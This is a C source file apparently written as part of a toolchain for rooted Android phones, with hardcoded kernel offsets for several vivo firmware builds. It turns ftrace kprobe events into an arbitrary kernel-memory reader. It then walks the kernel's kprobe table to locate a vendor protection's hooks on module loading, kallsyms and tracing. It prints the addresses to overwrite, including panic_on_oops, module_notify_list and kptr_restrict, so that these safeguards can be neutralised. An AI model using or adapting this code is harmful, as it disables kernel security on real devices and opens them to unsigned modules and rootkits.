#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/wait.h>
#include <sys/types.h>
#include <sys/syscall.h>

#define TR "/sys/kernel/tracing"

static unsigned long long slide;

static void wrfile(const char *path, const char *s) {
    char b[512];
    size_t n = strlen(s);
    if (n > sizeof(b) - 2) n = sizeof(b) - 2;
    memcpy(b, s, n);
    if (n == 0 || b[n-1] != '\n') b[n++] = '\n';
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd >= 0) { (void)!write(fd, b, n); close(fd); }
}
static void appfile(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd >= 0) { (void)!write(fd, s, strlen(s)); close(fd); }
}
static int readfile(const char *path, char *buf, int cap) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    int n = 0, r;
    while (n < cap - 1 && (r = read(fd, buf + n, cap - 1 - n)) > 0) n += r;
    close(fd);
    buf[n] = 0;
    return n;
}

static int kread_multi(const unsigned long long *addrs, unsigned long long *vals, int n) {
    if (n <= 0 || n > 100) return -1;
    char line[8192]; int off = 0;
    off += snprintf(line + off, sizeof(line) - off, "p:kr __arm64_sys_getpid ");
    for (int i = 0; i < n; i++)
        off += snprintf(line + off, sizeof(line) - off, "v%d=@0x%llx:x64 ", i, addrs[i]);
    off += snprintf(line + off, sizeof(line) - off, "\n");

    wrfile(TR "/tracing_on", "0");
    wrfile(TR "/events/kprobes/enable", "0");
    wrfile(TR "/kprobe_events", "\n");
    appfile(TR "/kprobe_events", line);
    wrfile(TR "/events/kprobes/enable", "1");
    wrfile(TR "/trace", "\n");
    wrfile(TR "/tracing_on", "1");
    {
        pid_t c = fork();
        if (c == 0) {
            const char *tp = getenv("TRIG");
            if (!tp || !*tp) tp = "/data/local/tmp/trig";
            execl(tp, tp, NULL);
            _exit(1);
        }
        int st; waitpid(c, &st, 0);
    }
    wrfile(TR "/tracing_on", "0");
    wrfile(TR "/events/kprobes/enable", "0");

    static char buf[1 << 20];
    int len = readfile(TR "/trace", buf, sizeof(buf));
    if (len <= 0) { wrfile(TR "/kprobe_events", "\n"); return -1; }
    for (int i = 0; i < n; i++) {
        char key[16]; snprintf(key, sizeof(key), "v%d=0x", i);
        char *p = strstr(buf, key);
        if (!p) { wrfile(TR "/kprobe_events", "\n"); return -1; }
        p += strlen(key);
        vals[i] = strtoull(p, NULL, 16);
    }
    wrfile(TR "/kprobe_events", "\n");
    return 0;
}
static unsigned long long kread(unsigned long long a) {
    unsigned long long v = 0;
    if (kread_multi(&a, &v, 1)) return 0;
    return v;
}

struct hkd_profile {
    const char *id;
    unsigned long long funcs[11];
    unsigned long long kprobe_table;
    unsigned long long aggr_pre_handler;
    unsigned long long panic_on_oops;
    unsigned long long module_notify_head;
    unsigned long long kptr_restrict;
};

/* 17.2.12.1 (g9219fdbf541a-ab16467006) */
static const struct hkd_profile PROF_NEW = {
    "new",
    {
        0xffffffc08017b108ULL, /* load_module */
        0xffffffc080179e40ULL, /* __arm64_sys_finit_module */
        0xffffffc080179bb4ULL, /* __arm64_sys_init_module */
        0xffffffc08017d838ULL, /* complete_formation */
        0xffffffc08017dc0cULL, /* do_init_module */
        0xffffffc0801d9c0cULL, /* write_enabled_file_bool */
        0xffffffc0801d98a4ULL, /* kprobe_seq_start */
        0xffffffc0801423a4ULL, /* proc_dointvec_minmax_sysadmin */
        0xffffffc08018127cULL, /* module_sect_read */
        0xffffffc0801803fcULL, /* modules_open */
        0xffffffc0801ab764ULL, /* kallsyms_open */
    },
    0xffffffc08235ebb8ULL, /* kprobe_table */
    0xffffffc0801d70f8ULL, /* aggr_pre_handler */
    0xffffffc08214a8b8ULL, /* panic_on_oops */
    0xffffffc0821cc368ULL, /* module_notify_list.head */
    0xffffffc08213baf8ULL, /* kptr_restrict */
};

#ifdef X300_BUILD
/* vivo X300 Pro EU (V2514), 6.12.58-android16-6-g09eda8c8505a-ab15950084-4k */
static const struct hkd_profile PROF_X300 = {
    "x300pro",
    {
        0xffffffc0805029e8ULL, /* load_module */
        0xffffffc080501940ULL, /* __arm64_sys_finit_module */
        0xffffffc080501638ULL, /* __arm64_sys_init_module */
        0x0000000000000000ULL, /* complete_formation (inlined in 6.12.58) */
        0xffffffc080505b70ULL, /* do_init_module */
        0xffffffc08055347cULL, /* write_enabled_file_bool */
        0xffffffc080553114ULL, /* kprobe_seq_start */
        0xffffffc0804d3650ULL, /* proc_dointvec_minmax_sysadmin */
        0xffffffc080508d98ULL, /* module_sect_read */
        0xffffffc080507e78ULL, /* modules_open */
        0xffffffc08052a834ULL, /* kallsyms_open */
    },
    0xffffffc08279fb68ULL, /* kprobe_table */
    0xffffffc080550c60ULL, /* aggr_pre_handler */
    0xffffffc08254ded0ULL, /* panic_on_oops */
    0xffffffc0825d7768ULL, /* module_notify_list.head */
    0xffffffc08253c218ULL, /* kptr_restrict */
};
#endif

#ifdef X500_BUILD
/* vivo X500 Pro Max (V2610), 6.18.21-android17-5-g9342cbc81749-ab16234377-4k */
static const struct hkd_profile PROF_X500 = {
    "x500promax",
    {
        0xffffffc080abbed0ULL, /* load_module */
        0xffffffc080564d44ULL, /* __arm64_sys_finit_module */
        0xffffffc080564a30ULL, /* __arm64_sys_init_module */
        0x0000000000000000ULL, /* complete_formation (inlined in 6.18.21) */
        0xffffffc080568a50ULL, /* do_init_module */
        0xffffffc0805b1f04ULL, /* write_enabled_file_bool */
        0xffffffc0805b1b90ULL, /* kprobe_seq_start */
        0xffffffc080537becULL, /* proc_dointvec_minmax_sysadmin */
        0xffffffc08056bec0ULL, /* module_sect_read */
        0xffffffc08056b014ULL, /* modules_open */
        0xffffffc08058bdd0ULL, /* kallsyms_open */
    },
    0xffffffc082960e00ULL, /* kprobe_table */
    0xffffffc0805af510ULL, /* aggr_pre_handler */
    0xffffffc0826fd9e8ULL, /* panic_on_oops */
    0xffffffc082788688ULL, /* module_notify_list.head */
    0xffffffc0826ed9c0ULL, /* kptr_restrict */
};
#endif

/* 17.2.11.3 / 16.1.18.6 (g94150e51ff28-ab16242081) */
static const struct hkd_profile PROF_OLD = {
    "old",
    {
        0xffffffc08017b0ecULL, /* load_module */
        0xffffffc080179e24ULL, /* __arm64_sys_finit_module */
        0xffffffc080179b98ULL, /* __arm64_sys_init_module */
        0xffffffc08017d81cULL, /* complete_formation */
        0xffffffc08017dbf0ULL, /* do_init_module */
        0xffffffc0801d9b64ULL, /* write_enabled_file_bool */
        0xffffffc0801d97fcULL, /* kprobe_seq_start */
        0xffffffc080142388ULL, /* proc_dointvec_minmax_sysadmin */
        0xffffffc080181260ULL, /* module_sect_read */
        0xffffffc0801803e0ULL, /* modules_open */
        0xffffffc0801ab6bcULL, /* kallsyms_open */
    },
    0xffffffc08235ebb8ULL, /* kprobe_table */
    0xffffffc0801d7050ULL, /* aggr_pre_handler */
    0xffffffc08214a8b8ULL, /* panic_on_oops */
    0xffffffc0821cc368ULL, /* module_notify_list.head */
    0xffffffc08213baf8ULL, /* kptr_restrict */
};

static const struct hkd_profile *g_prof;

static const struct hkd_profile *select_profile(void) {
#ifdef X300_BUILD
    return &PROF_X300;
#elif defined(X500_BUILD)
    return &PROF_X500;
#else
    const char *p = getenv("KPROFILE");
    if (p && *p)
        return (!strcmp(p, "old") || !strcmp(p, "17.2.11.3") || !strcmp(p, "16.1.18.6")) ? &PROF_OLD : &PROF_NEW;
    char rel[256] = "";
    int fd = open("/proc/sys/kernel/osrelease", O_RDONLY);
    if (fd >= 0) {
        int n = (int)read(fd, rel, sizeof(rel) - 1);
        close(fd);
        if (n > 0) rel[n] = 0;
    }
    return strstr(rel, "g94150e51ff28") ? &PROF_OLD : &PROF_NEW;
#endif
}

static int is_target_func(unsigned long long addr) {
    for (size_t i = 0; i < 11; i++)
        if (g_prof->funcs[i] && addr == g_prof->funcs[i] + slide) return 1;
    return 0;
}

int main(int argc, char **argv) {
    if (geteuid() != 0) { fprintf(stderr, "NOT ROOT (euid=%d)\n", geteuid()); return 2; }
    const char *e = getenv("KSSLIDE");
    if (e && *e) {
        slide = strtoull(e, NULL, 16);
    } else {
        FILE *sf = fopen("/data/local/tmp/kslide", "r");
        if (!sf) { perror("kslide"); return 1; }
        if (fscanf(sf, "%llx", &slide) != 1) { fprintf(stderr, "bad kslide\n"); return 1; }
        fclose(sf);
    }
    g_prof = select_profile();
    printf("[hkdprobe] profile=%s slide=%#llx\n", g_prof->id, slide);

    if (argc >= 2 && !strcmp(argv[1], "neut")) {
        int all = (argc >= 3 && !strcmp(argv[2], "--all"));
        unsigned long long kt = g_prof->kprobe_table + slide;
        unsigned long long aggr_pre = g_prof->aggr_pre_handler + slide;
        unsigned long long ba[64], bv[64];
        for (int i = 0; i < 64; i++) ba[i] = kt + i * 8;
        if (kread_multi(ba, bv, 64)) { printf("ERR bucket read\n"); return 1; }
        unsigned long long targets[128]; int nt = 0;
        for (int i = 0; i < 64; i++) {
            unsigned long long node = bv[i];
            int steps = 0;
            while (node && steps < 64) {
                unsigned long long entries[64]; int ne = 0;
                entries[ne++] = node;
                unsigned long long lhead = node + 0x10;
                unsigned long long cur = kread(lhead);
                int ls = 0;
                while (cur && cur != lhead && ne < 64 && ls < 32) {
                    entries[ne++] = cur - 0x10;
                    cur = kread(cur);
                    ls++;
                }
                for (int k = 0; k < ne; k++) {
                    unsigned long long E = entries[k];
                    unsigned long long a[2] = { E + 0x28, E + 0x40 }, v[2];
                    if (kread_multi(a, v, 2)) continue;
                    if (!is_target_func(v[0])) continue;
                    if (!all && (v[1] == 0 || v[1] == aggr_pre)) continue;
                    if (all && v[1] == aggr_pre) continue;
                    if (nt < 128) targets[nt++] = E + 0x40;
                }
                unsigned long long nxt = kread(node);
                node = nxt;
                steps++;
            }
        }
        /* always-neutralize extras: panic_on_oops FIRST (falls before guard writes fault) */
        targets[nt++] = g_prof->panic_on_oops + slide; /* panic_on_oops */
        targets[nt++] = g_prof->module_notify_head + slide; /* module_notify_list.head */
        targets[nt++] = g_prof->kptr_restrict + slide; /* kptr_restrict */
        printf("NEUT=");
        for (int i = 0; i < nt; i++) printf("%s%llx", i ? "," : "", targets[i]);
        printf("\n");
        return 0;
    }
    fprintf(stderr, "usage: %s neut [--all]\n", argv[0]);
    return 1;
}
